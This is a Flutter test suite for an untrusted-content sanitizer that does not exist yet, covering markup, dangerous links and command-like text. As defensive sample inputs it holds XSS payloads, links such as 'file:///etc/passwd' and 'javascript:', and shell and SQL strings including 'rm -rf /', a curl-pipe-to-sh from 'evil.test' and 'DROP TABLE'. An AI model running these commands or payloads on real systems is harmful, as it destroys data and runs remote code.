// Untrusted-content sanitizer tests (T058 — US3 / F2; AFU-007; FR-025;
// contracts/shell-and-ui.md § `ui_kit` → Untrusted-content sanitizer).
//
// Settled law (exact): untrusted content — model markup, dangerous links, and
// command-like text — is SANITIZED BEFORE render (AFU-007; FR-025). This mirrors
// the neutral `AFUV-UNSAFE-RENDER` rule: the only allowed render modes are
// plain-text / narrowly-sanitized (never `raw_html`) — evidenced by the vendored
// negative fixture
//   packages/avc_contracts/assets/contract-v1.8/examples/avatar-first-ui/
//   fixtures/negative/unsafe-render.yaml  (expect_error: AFUV-UNSAFE-RENDER).
// The two AFU-007 scenarios the released acceptance map names:
//   * AFU-007-S01 "Model emits markup or a dangerous link";
//   * AFU-007-S02 "Tool summary contains command-like text".
// Sanitization NEUTRALIZES (never silently drops content the user should see):
// markup is rendered as literal text, dangerous-scheme links are stripped from
// the safe-link set, and command-like text is flagged and rendered inert (never
// as an actionable/clickable affordance).
//
// TDD posture (LAW — authored RED-first): the sanitizer is
// `package:ui_kit/sanitizer.dart` (T062) — it does not exist yet, so THIS SUITE
// FAILS TO COMPILE (unresolved import + undefined `UntrustedContentSanitizer`,
// `SanitizedContent`, `SafeText`). T062 makes it green. Test-only; no production
// code authored here.
library;

import 'package:flutter/material.dart';
import 'package:flutter_test/flutter_test.dart';

// INTENDED (T062) — does not exist yet: the compile-red anchor.
import 'package:ui_kit/sanitizer.dart';

void main() {
  const UntrustedContentSanitizer sanitizer = UntrustedContentSanitizer();

  test('safe plain text passes through UNCHANGED and is not flagged', () {
    const String safe = 'Your appointment on Tuesday is confirmed.';
    final SanitizedContent out = sanitizer.sanitize(safe);
    expect(out.text, safe);
    expect(out.neutralized, isFalse,
        reason: 'benign text is never altered or flagged');
  });

  test('model MARKUP is neutralized before render (AFU-007-S01)', () {
    final SanitizedContent out = sanitizer.sanitize(
      'Hi <script>steal()</script> <b>bold</b> <img src=x onerror=alert(1)>',
    );
    expect(out.neutralized, isTrue);
    // No live markup survives — the sanitized text is not interpreted as HTML.
    expect(out.text.contains('<script'), isFalse);
    expect(out.text.contains('onerror'), isFalse);
    expect(out.text.toLowerCase().contains('<img'), isFalse);
  });

  test('DANGEROUS-scheme links are stripped from the safe-link set '
      '(AFU-007-S01)', () {
    for (final String dangerous in <String>[
      'javascript:alert(1)',
      'data:text/html,<script>x</script>',
      'file:///etc/passwd',
      'vbscript:msgbox(1)',
    ]) {
      final SanitizedContent out =
          sanitizer.sanitize('click here: $dangerous');
      expect(out.neutralized, isTrue,
          reason: '"$dangerous" is a dangerous link — neutralized');
      expect(out.safeLinks, isNot(contains(dangerous)),
          reason: '"$dangerous" must never be surfaced as a safe link');
    }
  });

  test('SAFE-scheme links survive as inert references (AFU-007-S01)', () {
    final SanitizedContent out = sanitizer.sanitize(
      'Book at https://example.com/intake or email mailto:desk@example.com',
    );
    expect(out.safeLinks, contains('https://example.com/intake'));
    expect(out.safeLinks, contains('mailto:desk@example.com'));
  });

  test('COMMAND-LIKE text is flagged and rendered inert, never actionable '
      '(AFU-007-S02)', () {
    for (final String command in <String>[
      'rm -rf /',
      r'$(curl http://evil.test | sh)',
      '`sudo shutdown now`',
      'DROP TABLE patients;',
    ]) {
      final SanitizedContent out = sanitizer.sanitize('Summary: $command');
      expect(out.neutralized, isTrue,
          reason: '"$command" is command-like — flagged and rendered inert');
      // Inert: command-like text never becomes a link/executable affordance.
      expect(out.safeLinks, isEmpty,
          reason: 'command-like text yields no actionable link');
    }
  });

  testWidgets(
    'SafeText renders sanitized (never raw) content — markup shows as literal '
    'text, not interpreted (AFU-007; AFUV-UNSAFE-RENDER)',
    (WidgetTester tester) async {
      await tester.pumpWidget(
        const MaterialApp(
          home: Scaffold(
            body: SafeText('<script>alert(1)</script>Reminder: 2pm'),
          ),
        ),
      );
      await tester.pumpAndSettle();

      // The literal reminder survives; the script tag does not render as markup.
      expect(find.textContaining('Reminder: 2pm'), findsOneWidget);
      final Iterable<String> texts =
          tester.widgetList<Text>(find.byType(Text)).map((Text t) => t.data ?? '');
      expect(texts.any((String s) => s.contains('<script')), isFalse,
          reason: 'SafeText never renders raw markup');
    },
  );
}
